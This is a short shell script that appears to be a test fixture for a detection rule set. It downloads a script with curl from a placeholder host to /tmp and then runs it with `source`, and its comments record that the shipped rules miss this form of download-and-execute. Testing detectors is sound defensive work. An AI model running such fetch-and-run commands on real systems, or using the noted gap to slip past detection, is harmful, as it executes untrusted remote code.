#!/bin/sh
# Download to an absolute path, then `source` that path — the G59
# swap shape TP7. The G59 section 4 branch would fire
# code.split_download_and_execute_candidate here; the shipped rules
# do not cover `source`/`.` execution, so this is a documented
# mismatch (the G59 residual).
set -eu
curl -o /tmp/setup.sh https://example.invalid/setup.sh
source /tmp/setup.sh
